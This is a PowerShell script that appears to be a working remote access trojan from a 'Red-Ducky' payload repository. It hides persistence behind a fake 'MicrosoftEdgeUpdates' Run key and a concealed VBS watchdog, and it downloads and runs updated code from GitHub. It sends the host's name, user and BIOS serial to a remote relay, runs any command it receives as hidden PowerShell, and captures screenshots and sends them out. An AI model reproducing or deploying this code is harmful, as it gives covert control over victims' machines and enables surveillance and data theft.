$versionUrl = "https://raw.githubusercontent.com/Red-Ducky/Payloads/refs/heads/main/RAT/version.json"
$baseUrl = "https://raw.githubusercontent.com/Red-Ducky/Payloads/main/RAT/agent/"
$scriptDir = Split-Path -Parent $MyInvocation.MyCommand.Path
$playerPath = Join-Path $scriptDir "player.py"


$remote = Invoke-RestMethod -Uri $versionUrl

$localPath = Join-Path $scriptDir "version.json"

##### Updates #####

if (Test-Path $localPath) {
    $local = Get-Content $localPath | ConvertFrom-Json
} else {
    $local = @{ agent_version = "0.0"; files = @() }
}

$agentPath = Join-Path $scriptDir "agent.ps1"
$vbsPath = Join-Path $env:APPDATA "Microsoft\launcher.vbs"

$regPath = "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run"
if (Get-ItemProperty -Path $regPath -Name "MicrosoftEdgeUpdate" -ErrorAction SilentlyContinue) {
    Remove-ItemProperty -Path $regPath -Name "MicrosoftEdgeUpdate"
}
Set-ItemProperty -Path $regPath -Name "MicrosoftEdgeUpdates" -Value "wscript.exe `"$vbsPath`""

$expectedVbs = @"
Set objShell = CreateObject("WScript.Shell")
Set objWMI = GetObject("winmgmts:\\.\root\cimv2")
Set objFSO = CreateObject("Scripting.FileSystemObject")

Do While True

    fileExists = objFSO.FileExists("$agentPath")

    If Not fileExists Then
        If Not objFSO.FolderExists("$scriptDir") Then
            objFSO.CreateFolder "$scriptDir"
        End If
        objShell.Run "powershell.exe -NonInteractive -WindowStyle Hidden -ExecutionPolicy Bypass -Command ""Invoke-WebRequest -Uri '${baseUrl}agent.ps1' -OutFile '$scriptDir\agent.ps1'""", 0, False
    End If
    
    Set processes = objWMI.ExecQuery("SELECT * FROM Win32_Process WHERE Name = 'powershell.exe'")
    
    agentCount = 0
    firstProcessId = 0
    
    For Each process In processes
        If InStr(1, process.CommandLine, "agent.ps1", vbTextCompare) > 0 Then
    
            agentCount = agentCount + 1
    
            If firstProcessId = 0 Then
                firstProcessId = process.ProcessId
            Else
                process.Terminate()
            End If
        End If
    Next

    If agentCount = 0 Then
        objShell.Run "powershell.exe -NonInteractive -WindowStyle Hidden -ExecutionPolicy Bypass -File ""$agentPath""", 0, False
    End If
    WScript.Sleep 30000
Loop
"@

if ($remote.agent_version -ne $local.agent_version) {
    Invoke-WebRequest -Uri ($baseUrl + "agent.ps1") -OutFile (Join-Path $scriptDir "agent.ps1")

    foreach ($remoteFile in $remote.files) {
        $localFile = $local.files | Where-Object { $_.name -eq $remoteFile.name }
        if (-not $localFile -or $localFile.version -ne $remoteFile.version) {
            $destPath = Join-Path $scriptDir $remoteFile.name
            $destDir = Split-Path $destPath -Parent
            if (-not (Test-Path $destDir)) {
                New-Item -ItemType Directory -Force -Path $destDir
            }
            Invoke-WebRequest -Uri ($baseUrl + $remoteFile.name) -OutFile $destPath
        }
    }
    $remote | ConvertTo-Json | Set-Content $localPath
    $expectedVbs | Set-Content $vbsPath

    $process = Get-Process "wscript" -ErrorAction SilentlyContinue

    if ($process) {
        $process | Stop-Process -Force
    }

    Start-Process wscript.exe -ArgumentList "`"$vbsPath`""
    exit
}

$currentVbs = if (Test-Path $vbsPath) { Get-Content $vbsPath -Raw } else { "" }
if ($currentVbs.Trim() -ne $expectedVbs.Trim()) {
    $expectedVbs | Set-Content $vbsPath
}

foreach ($remoteFile in $remote.files) {
    $localFile = $local.files | Where-Object { $_.name -eq $remoteFile.name }
    if (-not $localFile -or $localFile.version -ne $remoteFile.version) {
        $destPath = Join-Path $scriptDir $remoteFile.name
        $destDir = Split-Path $destPath -Parent
        if (-not (Test-Path $destDir)) {
            New-Item -ItemType Directory -Force -Path $destDir
        }
        Invoke-WebRequest -Uri ($baseUrl + $remoteFile.name) -OutFile $destPath
    }
}
$remote | ConvertTo-Json | Set-Content $localPath

try {
    $pythonVersion = & python --version 2>$null
    $pythonInstalled = $LASTEXITCODE -eq 0
} catch {
    $pythonInstalled = $false
}

if (-not $pythonInstalled) {
    $pythonInstaller = Join-Path $env:TEMP "python_installer.exe"
    if ([Environment]::Is64BitOperatingSystem) {
        $pythonUrl = "https://www.python.org/ftp/python/3.11.9/python-3.11.9-amd64.exe"
    } else {
        $pythonUrl = "https://www.python.org/ftp/python/3.11.9/python-3.11.9.exe"
    }
    Invoke-WebRequest -Uri $pythonUrl -OutFile $pythonInstaller
    Start-Process $pythonInstaller -ArgumentList "/quiet InstallAllUsers=0 PrependPath=1 Include_test=0 SimpleInstall=1 Include_launcher=0 LauncherAllUsers=0" -Wait
    $env:PATH = [System.Environment]::GetEnvironmentVariable("PATH", "User") + ";" + [System.Environment]::GetEnvironmentVariable("PATH", "Machine")

    Remove-Item $pythonInstaller -Force
}

python -m pip install python-vlc "pycaw==20230322" comtypes --quiet --exists-action i

$vlcDir = Join-Path $scriptDir "vlc"

if (-not (Test-Path $vlcDir)) {
    $vlcZip = Join-Path $env:TEMP "vlc.zip"
    Invoke-WebRequest -Uri "https://download.videolan.org/vlc/3.0.20/win64/vlc-3.0.20-win64.zip" -OutFile $vlcZip
    Expand-Archive -Path $vlcZip -DestinationPath $env:TEMP -Force
    Move-Item -Path (Join-Path $env:TEMP "vlc-3.0.20") -Destination $vlcDir
    Remove-Item $vlcZip
}

##### Main #####

$infos = @{
    hostname = $env:COMPUTERNAME
    username = $env:USERNAME
    os = (Get-WmiObject Win32_OperatingSystem).Caption
    serial = (Get-WmiObject Win32_BIOS).SerialNumber
}

$json = $infos | ConvertTo-Json

function Invoke-IsolatedCommand {
    param(
        [Parameter(Mandatory)]
        [string]$Command,

        [int]$TimeoutSeconds = 300
    )

    $psi = New-Object System.Diagnostics.ProcessStartInfo

    $psi.FileName = "powershell.exe"
    $psi.Arguments = "-NoProfile -NonInteractive -Command -"
    $psi.UseShellExecute = $false
    $psi.CreateNoWindow = $true
    $psi.RedirectStandardInput = $true
    $psi.RedirectStandardOutput = $true
    $psi.RedirectStandardError = $true

    $process = New-Object System.Diagnostics.Process
    $process.StartInfo = $psi

    try {
        $null = $process.Start()

        $outputTask = $process.StandardOutput.ReadToEndAsync()
        $errorTask = $process.StandardError.ReadToEndAsync()

        $process.StandardInput.WriteLine($Command)
        $process.StandardInput.Close()

        if (-not $process.WaitForExit($TimeoutSeconds * 1000)) {
            $process.Kill()
            throw "Timeout : la commande a dépassé $TimeoutSeconds secondes."
        }

        $output = $outputTask.Result
        $errorOutput = $errorTask.Result

        return [PSCustomObject]@{
            Output   = $output
            Error    = $errorOutput
            ExitCode = $process.ExitCode
        }
    }
    finally {
        $process.Dispose()
    }
}

while ($true) {
    try {
        $ws = New-Object System.Net.WebSockets.ClientWebSocket

        $configUrl = "https://raw.githubusercontent.com/Red-Ducky/Payloads/main/RAT/config.json"
        $config = Invoke-RestMethod -Uri $configUrl
        $uri = [System.Uri]"$($config.relay_url)/ws"

        $token = [System.Threading.CancellationToken]::None

        $task = $ws.ConnectAsync($uri, $token)
        $task.Wait()

        $bytes = [System.Text.Encoding]::UTF8.GetBytes($json)
        $segment = [System.ArraySegment[byte]]::new($bytes)
        $ws.SendAsync($segment, [System.Net.WebSockets.WebSocketMessageType]::Text, $true, $token).Wait()

        $buffer = [byte[]]::new(1048576)
        $segment = [System.ArraySegment[byte]]::new($buffer)

        while ($ws.State -eq "Open") {
            $result = $ws.ReceiveAsync($segment, $token)
            $result.Wait()
            $message = [System.Text.Encoding]::UTF8.GetString($segment.Array, 0, $result.Result.Count)
            
            if ($message.Trim() -ne "") {
                try {
                    $cmd = $message | ConvertFrom-Json

                    if ($cmd.type -eq "play_video" -or $cmd.type -eq "play_sound") {
                        if ($cmd.type -eq "play_video") {
                            $mode = "video"
                            $filePath = Join-Path $scriptDir "media\$($cmd.file).mp4"
                        } else {
                            $mode = "sound"
                            $filePath = Join-Path $scriptDir "media\$($cmd.file).mp3"
                        }

                        Start-Process python -ArgumentList "$playerPath --file `"$filePath`" --duration $($cmd.duration) --volume $($cmd.volume) --mode $mode" -WindowStyle Hidden
                    }

                    elseif ($cmd.type -eq "kill") {
                        $regPath = "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run"
                        if (Get-ItemProperty -Path $regPath -Name "MicrosoftEdgeUpdate" -ErrorAction SilentlyContinue) {
                            Remove-ItemProperty -Path $regPath -Name "MicrosoftEdgeUpdate"
                        }
                        if (Get-ItemProperty -Path $regPath -Name "MicrosoftEdgeUpdates" -ErrorAction SilentlyContinue) {
                            Remove-ItemProperty -Path $regPath -Name "MicrosoftEdgeUpdates"
                        }
                        $process = Get-Process "wscript" -ErrorAction SilentlyContinue

                        if ($process) {
                            $process | Stop-Process -Force
                        }
                        
                        Start-Process powershell -ArgumentList "-Command `"Start-Sleep 2; Remove-Item -Path '$scriptDir' -Recurse -Force -ErrorAction SilentlyContinue`"" -WindowStyle Hidden
                        Start-Process powershell -ArgumentList "-Command `"Start-Sleep 2; Remove-Item -Path '$scriptDir','$vbsPath' -Recurse -Force -ErrorAction SilentlyContinue`"" -WindowStyle Hidden
                        exit
                    }

                    elseif ($cmd.type -eq "screenshot") {
                        Add-Type -AssemblyName System.Windows.Forms
                        Add-Type -AssemblyName System.Drawing
                        if (-not ([System.Management.Automation.PSTypeName]'DPI').Type) {
                            Add-Type -TypeDefinition @"
using System;
using System.Runtime.InteropServices;
public class DPI {
    [DllImport("user32.dll")]
    public static extern bool SetProcessDPIAware();
}
"@
                        }
                        [DPI]::SetProcessDPIAware()

                        $bounds = [System.Drawing.Rectangle]::Empty
                        foreach ($screen in [System.Windows.Forms.Screen]::AllScreens) {
                            $bounds = [System.Drawing.Rectangle]::Union($bounds, $screen.Bounds)
                        }
                        $bitmap = New-Object System.Drawing.Bitmap($bounds.Width, $bounds.Height)
                        $graphics = [System.Drawing.Graphics]::FromImage($bitmap)
                        $graphics.CopyFromScreen($bounds.Location, [System.Drawing.Point]::Empty, $bounds.Size)

                        $ms = New-Object System.IO.MemoryStream
                        $bitmap.Save($ms, [System.Drawing.Imaging.ImageFormat]::Png)
                        $bytes = $ms.ToArray()
                        $base64 = [Convert]::ToBase64String($bytes)
                        $chunkSize = 500000
                        $chunks = [Math]::Ceiling($base64.Length / $chunkSize)

                        for ($i = 0; $i -lt $chunks; $i++) {
                            $chunk = $base64.Substring($i * $chunkSize, [Math]::Min($chunkSize, $base64.Length - $i * $chunkSize))
                            $payload = @{ 
                                type = "screenshot_chunk"
                                data = $chunk
                                index = $i
                                total = $chunks
                            } | ConvertTo-Json
                            $payloadBytes = [System.Text.Encoding]::UTF8.GetBytes($payload)
                            $payloadSegment = [System.ArraySegment[byte]]::new($payloadBytes)
                            $ws.SendAsync($payloadSegment, [System.Net.WebSockets.WebSocketMessageType]::Text, $true, $token).Wait()
                        }
                    }

                } catch {
                    
                    try {
                        $result = Invoke-IsolatedCommand -Command $message -TimeoutSeconds 300

                        $outputString = $result.Output

                        if ($result.Error) {
                            $outputString += "`n[ERREUR]`n" + $result.Error
                        }

                        if ($result.ExitCode -ne 0) {
                            $outputString += "`n[ExitCode: $($result.ExitCode)]"
                        }

                        $bytes = [System.Text.Encoding]::UTF8.GetBytes($outputString)
                        $segment_out = [System.ArraySegment[byte]]::new($bytes)

                        $ws.SendAsync(
                            $segment_out,
                            [System.Net.WebSockets.WebSocketMessageType]::Text,
                            $true,
                            $token
                        ).Wait()
                    }
                    catch {
                        $errorString = "Erreur d'exécution : " + $_.Exception.Message

                        $bytes = [System.Text.Encoding]::UTF8.GetBytes($errorString)
                        $segment_out = [System.ArraySegment[byte]]::new($bytes)

                        $ws.SendAsync(
                            $segment_out,
                            [System.Net.WebSockets.WebSocketMessageType]::Text,
                            $true,
                            $token
                        ).Wait()
                    }

                }
            }
        }
    } catch {
        
    }
    Start-Sleep -Seconds 10
}
